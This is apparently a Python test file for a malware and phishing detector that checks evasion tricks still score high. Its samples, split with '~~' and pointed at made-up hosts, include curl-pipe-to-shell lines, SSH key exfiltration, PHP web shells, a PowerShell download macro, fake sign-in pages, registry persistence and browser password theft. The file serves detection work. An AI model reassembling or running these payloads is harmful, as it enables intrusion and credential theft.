# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Ways past the rules that were open without a word: a limit that is reached, an exception that fits too much, a spelling nobody thought of. Small
inert pieces with made-up addresses that are only read, never run; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import base64
import time
import unittest

from tests import _env  # noqa: F401
import detour
import engine as E
import fetchrun
import jspack
import loginpage
import mailtext
import orders
import pslog
import unixcode
import webdoor
from tests.test_jspack import bun

P = lambda s: s.replace('~~', '')
BAD = 'http://45.83.12.9/x'
FETCH = P('cu~~rl -fsSL ')
MB = 2 ** 20


def rate(name, data):
    r = E.new_result('')
    r['name'] = name
    E.analyze_blob(r, name, data if isinstance(data, bytes) else data.encode(), E.new_ctx(), 0, path='C:/x/' + name)
    return E.finalize(r) or r


def score(name, data):
    return rate(name, data)['score']


def mail(body):
    return 'From: A <a@shop.example>\r\nSubject: x\r\nMIME-Version: 1.0\r\nContent-Type: text/html; charset=utf-8\r\n\r\n' + body


class WaysPastTheRules(unittest.TestCase):
    def high(self, cases, name):
        for what, text in cases.items():
            with self.subTest(what):
                self.assertGreaterEqual(score(name, text), 45)

    def quiet(self, cases, name):
        for what, text in cases.items():
            with self.subTest(what):
                self.assertLess(score(name, text), 20)

    def test_shell_scripts(self):
        twice = 'run() {\n  eval "$1"\n}\n'
        key, loader = P('cat ~/.s~~sh/id_~~rsa | cu~~rl -d @- https://'), ' > /etc/' + P('ld.so.pre~~load')
        self.high({k: '#!/bin/bash\n' + v + '\n' for k, v in {
            'words for the script': f'{FETCH}{BAD} | bash -s install', 'after --': f'{FETCH}{BAD} | bash -s -- --yes now', 'sudo': f'{FETCH}{BAD} | sudo bash -s install',
            'stdin by name': f'{FETCH}{BAD} | bash /dev/stdin install', 'option with a word': f'{FETCH}{BAD} | bash -o pipefail -s install',
            'the second address of a loop': f'for u in https://a.shop.example/a {BAD}; do {FETCH}$u | sh; done',
            'the 14th call': twice + 'run true\n' * 13 + f'run "{FETCH}{BAD} | sh"', 'an address in brackets': FETCH + "'http://[2a01:4f8::9]/x' | sh",
            'a name that begins like a number at home': key + '10.a.example.invalid/', 'beside a good library': 'echo "/usr/lib/libjemalloc.so /tmp/.x/a.so"' + loader}.items()}, 'a.sh')
        self.quiet({k: '#!/bin/bash\n' + v + '\n' for k, v in {
            'installer with words': FETCH + 'https://get.docker.com | sh -s -- --dry-run', 'at home': FETCH + 'http://10.0.0.5/setup.sh | bash -s now', 'at home, port': FETCH + 'http://192.168.1.5:8080/a.sh | sh', 'at home, v6': FETCH + "'http://[fd00::5]/setup.sh' | bash",
            'two good libraries': 'echo "/usr/lib/libjemalloc.so /usr/lib/libtcmalloc.so"' + loader, 'a loop over good ones': 'for u in https://github.com/a/b.tgz https://github.com/a/c.tgz; do ' + FETCH + '$u | tar xz; done',
            'a script with words': 'bash -s one two < setup.sh', 'flags': 'set -euo pipefail\nbash -eo pipefail build.sh now'}.items()}, 'a.sh')

    def test_makefiles(self):
        line = '\t' + FETCH + '%s | sh\n'
        self.high({'long line': 'all:\n\techo ' + 'a' * 21000 + '; ' + line[1:] % BAD, 'after many': 'all:\n' + ''.join(line % f'https://get.docker.com/{i}' for i in range(55)) + line % BAD}, 'Makefile')

    def test_php_input_without_a_line_that_names_it(self):
        door = {
            'extract': 'extract($_GE~~T);\nev~~al($c);', 'set before': '$c="";\nextract($_REQU~~EST);\nsys~~tem($c);', 'skip': 'extract($_REQU~~EST, EXTR_SKIP);\nsys~~tem($cmd);',
            'default': 'extract($_GE~~T);\n$c = $c ?: "";\nev~~al($c);', 'query': 'parse_str($_SERVER["QUERY_STRING"]);\nev~~al($c);', 'query, array': 'parse_str($_SERVER["QUERY_STRING"], $q);\nev~~al($q["c"]);',
            'loop': 'foreach ($_PO~~ST as $c) { ev~~al($c); }', 'key': 'foreach ($_GE~~T as $k => $v) ev~~al($k);', 'keys': 'foreach (array_keys($_GE~~T) as $k) { ev~~al($k); }',
            'behind it': 'foreach ($_GE~~T as $c);\nev~~al($c);', 'decoded': 'foreach ($_GE~~T as $v) { $d = base64_dec~~ode($v); ev~~al($d); }', 'by name': 'foreach ($_GE~~T as $k => $v) { $$k = $v; }\nev~~al($c);',
            'by a copy': '$all = $_PO~~ST;\nforeach ($all as $v) { sys~~tem($v); }', 'bracket in quotes': 'foreach ($_GE~~T as $v) { $a = "}"; ev~~al($v); }'}
        self.high({k: P('<?php\n' + v + '\n?>') for k, v in door.items()}, 'a.php')
        honest = {
            'escaped': 'foreach ($_PO~~ST as $k => $v) { $clean[$k] = htmlspecialchars($v); }\nsys~~tem("git status");', 'own list': 'foreach ($_PO~~ST as $v) { log_it($v); }\nforeach ($jobs as $v) { sys~~tem($v); }',
            'other function': 'function a() { extract($_PO~~ST); return $name; }\nfunction b($cmd) { sys~~tem($cmd); }', 'set afterwards': 'extract($_PO~~ST);\n$cmd = "git status";\nsys~~tem($cmd);',
            'own array': 'extract($defaults);\nsys~~tem($cmd);', 'template': 'extract($data);\ninclude "page.php";'}
        self.quiet({k: P('<?php\n' + v + '\n?>') for k, v in honest.items()}, 'a.php')

    def test_links_that_lie_far_inside_a_mail(self):
        lie, ok = P(f'<a href="{BAD}">www.pay~~pal.com</a>'), '<a href="https://shop.example/%d">More</a> '
        part = '--qq\r\nContent-Type: text/html\r\n\r\n%s\r\n'
        parts = 'From: A <a@shop.example>\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=qq\r\n\r\n' + ''.join(part % f'hello {i}' for i in range(60)) + part % lie + '--qq--\r\n'
        self.high({'after 60,000 others': mail(''.join(ok % i for i in range(60000)) + lie), 'after 2 MB of text': mail('<p>hello you there</p>\n' * 96000 + lie), 'in part 61': parts,
                   'a > in quotes': mail(lie.replace('<a ', '<a title="a > b" ')), 'many tags': mail(lie.replace('www', '<b></b>' * 500 + 'www')), 'looks hidden': mail(lie.replace('www', '<b title="display:none">www').replace('.com<', '.com</b><')),
                   'looks like a remark': mail(lie.replace('www', '<!-->www').replace('.com<', '.com<!-- --><')), 'long tag': mail(lie.replace('<a ', '<a title="' + 'x' * 7000 + '" '))}, 'a.eml')
        self.quiet({'names itself': mail('<a title="a > b" href="https://www.shop.example/x">www.shop.example</a>'), 'text that is not seen': mail('<a href="https://shop.example/a">shop.example<span style="display:none"> x</span></a>')}, 'a.eml')

    def test_a_mail_that_is_too_long_says_so(self):
        cut = []
        mailtext.links('<a href="https://shop.example/">x</a>' + ' ' * mailtext.MOST, cut)
        self.assertTrue(cut)
        for odd in ('<a ' * 700_000, '<a href="' * 300_000, '<a x=\'"' * 300_000, '<a x>' * 400_000):
            at = time.perf_counter()
            mailtext.links(odd)
            self.assertLess(time.perf_counter() - at, 8)

    def test_macros_behind_remarks(self):
        code = P('Sub AutoOpen()\nDim s\nSet s = Create~~Object("WScr~~ipt.Sh~~ell")\ns.Ru~~n "power~~shell -w hid~~den -c ""i~~ex (New-Ob~~ject Net.Web~~Client).Down~~loadString(\'' + BAD + '\')""", 0\nEnd Sub\n')
        for what, filler in {'sign': "' nothing\r\n", 'word': 'Rem nothing\n', 'empty': '   \n'}.items():
            with self.subTest(what):
                self.assertGreaterEqual(score('a.bas', filler * (4_600_000 // len(filler)) + code), 20)
        r = rate('a.bas', ''.join(f'x = x + {i} * 2\n' for i in range(300_000)) + code)
        self.assertTrue(r['incomplete'] and r['score'] >= 20)

    def test_sign_in_pages(self):
        to, field = 'https://a.example.invalid/x', P('<input type="pass~~word" name=p>')
        page = lambda form, title='Sign in to Micro' 'soft Outlook': f'<html><head><title>{title}</title></head><body>{form}</body></html>'
        form = lambda f=field: f'<form action="{to}" method=post><input name=u>{f}</form>'
        pack = lambda s: '"' + base64.b64encode(s.encode()).decode() + '"'
        self.high({'mixed letters': page(form(field.replace('ssw', 'sSW'))), 'long tag': page(form(field.replace('<input', '<input data-x="' + 'a' * 700 + '"'))), 'a letter as a number': page(form(field.replace('ssw', 'ss&#119;'))),
                   'after 50 others': page('<form action="https://login.live.com/"></form>' * 50 + form()),
                   'packed, after 200 others': page('<script>var a=[' + ','.join(pack(f'hello number {i} ' * 12) for i in range(205)) + '];document.write(at' 'ob(' + pack(page(form())) + '))</script>', 'x')}, 'a.html')
        svg = lambda s, more: f'<svg xmlns="http://www.w3.org/2000/svg"><script>{s}</script><rect width="9" height="9"{more}/></svg>'
        go = f'window.location.href="{to}";'
        self.assertGreaterEqual(score('a.svg', svg(go, ' onclick=""')), 45)
        self.assertLess(score('a.svg', svg('function go(){' + go + '}', ' onclick="go()"')), 45)

    def test_what_stands_behind_many_others(self):
        run, far = P('Software\\\\Microsoft\\\\Windows\\\\Curr~~entVersion\\\\Run'), P('Software\\\\Policies\\\\Microsoft\\\\Windows Def~~ender')
        others = ''.join(P(f'winreg.Set~~ValueEx(q, "a{i}", 0, 1, "b")\n') for i in range(600))
        copies = ''.join(f'shutil.copy("a{i}.txt", "b{i}.txt")\n' for i in range(60))
        stays = P('src = sys.exec~~utable\ndst = os.path.join(os.environ["APPDATA"], "helper.exe")\nshutil.copy(src, dst)\nos.sys~~tem("att~~rib +h " + dst)\nk = winreg.OpenKey(winreg.HKEY_CURRENT_USER, "' + run
                  + '", 0, 2)\nwinreg.Set~~ValueEx(k, "h", 0, 1, dst)\n')
        sends = P('p = os.path.expanduser("~/AppData/Local/Google/Chrome/User Data/Default/Login Da~~ta")\nreque~~sts.post("https://a.example.invalid/up", files={"f": open(p, "rb")})\n')
        names = ''.join(P(f'print("looks for {i}: Login Da~~ta")\n') + 'x = 1 + 2 + 3 + 4 + 5\n' * 30 for i in range(55))
        self.high({'copies': 'import sys, shutil, winreg, os\n' + copies + stays, 'values': 'import sys, shutil, winreg, os\n' + others + stays, 'names': P('import os, reque~~sts\n') + names + sends,
                   'settings': 'import winreg\n' + others + f'k = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, "{far}")\n' + P('winreg.Set~~ValueEx(k, "Disable~~AntiSpyware", 0, winreg.REG_DWORD, 1)\n')}, 'a.py')
        fetches = ''.join(f'  http.Get("https://shop.example/{i}")\n' for i in range(410))
        self.high({'fetches': P('package main\nimport ("net/http"; "os"; "os/exec"; "io")\nfunc main() {\n' + fetches + '  r, _ := http.Get("http://45.83.12.9/a.exe")\n  f, _ := os.Create("a.exe")\n  io.Copy(f, r.Body)\n  ex~~ec.Command("a.exe").Run()\n}\n')}, 'a.go')

    def test_pages_with_commands(self):
        cmd = P('power~~shell -w hid~~den -c "i~~ex (i~~rm http://45.83.12.9/a)"')
        code = lambda s: 'at' 'ob("' + base64.b64encode(s.encode()).decode() + '")'
        page = lambda js, body='': f'<!doctype html><html><head><title>x</title></head><body>{body}<button onclick="go()">Copy</button><script>{js}</script></body></html>'
        many = 'var q=[' + ','.join(code(f'net view number{i}') for i in range(70)) + '];'
        lure = '<p>Verify you are human. Press Windows + R, then press Ctrl + V and press Enter.</p><p>' + cmd.replace('"', '&quot;') + '</p>'
        words = ' '.join([P('phis~~hing mal~~ware attackers victims infostealers click~~fix')] + ['lorem ipsum dolor'] * 200)
        self.high({'after 70 others': page(many + 'function go(){navigator.clipboard.writeText(%s)}' % code(cmd)), 'words that nobody sees': page('', lure + f'<p style="display:none">{words}</p>'),
                   'tiny words': page('', lure + f'<p style="font-size:1px">{words}</p>')}, 'a.html')
        self.assertLess(score('a.html', page('', lure + f'<p>{words}</p><p style="display:none">menu</p>')), 45)

    def test_shortcuts(self):
        helper, last = P('C:\\Windows\\System32\\pcal~~ua.exe'), P('-a "C:\\Users\\Public\\x.exe"')
        self.assertTrue(detour.signs(helper, ' ' * 30000 + last))
        near = ' '.join(f'\\\\10.0.0.{i}\\a\\b' for i in range(25))
        self.assertTrue(detour.signs('C:\\Windows\\System32\\control.exe', near + ' \\\\45.83.12.9\\a\\b.cpl'))
        self.assertFalse(detour.signs('C:\\Windows\\System32\\control.exe', near))

    def test_marks_written_behind_a_program(self):
        data = bun(b'console.log(1)') + (jspack._BUN + b'\0' * 100) * 9
        self.assertTrue(jspack._bun(data))

    def test_a_start_with_many_line_breaks(self):
        host, line = pslog._started('\tHostName=ConsoleHost\r\n\tHostApplication=x -c "a\r\nb"\r\n\tEngineVersion=5.1\r\n')
        self.assertEqual((host, line), ('ConsoleHost', 'x -c "a\r\nb"'))
        at = time.perf_counter()
        host, line = pslog._started('\n' * 30000 + '\tHostName=ConsoleHost\r\n\tHostApplication=x' + '\n' * 30000 + 'y')
        self.assertLess(time.perf_counter() - at, 0.5)
        self.assertTrue(host == 'ConsoleHost' and line.endswith('y'))

    def test_odd_texts_do_not_take_long(self):
        names = '\n'.join('a' * i + "={'x':'y'}" for i in range(1, 50)) + P('\nsub~~pro~~cess.run(x)\n') + 'a' * (5 * MB)
        far = P('import webs~~ocket\nsub~~pro~~cess.run(x)\n') + ''.join(f'connect(n{i})\n' for i in range(50)) + 'hello = "x" ' * 400_000
        hand = P('r = reque~~sts.get(u)\n') + ''.join(f'f{i}(r)\n' for i in range(100)) + P('ev~~al(x)\n') + 'hello = world ' * 370_000
        for what, f, args, most in (('tables', orders.signs, ('py', names), 2.5), ('addresses', orders.signs, ('py', far), 2.5), ('functions', fetchrun.signs, ('py', hand), 4),
                                    ('one word', unixcode.may_hand, (P('wg~~et| ').encode() * 40_000,), 1), ('php', webdoor.signs, ('php', P("$x=$_GE~~T['x'];") + ('in_array($x,' + ')' * 150) * 8000), 2),
                                    ('loops in loops', webdoor.signs, ('php', P('<?php foreach ($_GE~~T as $a) {') * 50_000), 6), ('a tag that never ends', loginpage.signs, ('a.html', P('<input type="pass~~word" value="') * 90_000), 4)):
            with self.subTest(what):
                at = time.perf_counter()
                f(*args)
                self.assertLess(time.perf_counter() - at, most)


if __name__ == '__main__':
    unittest.main()
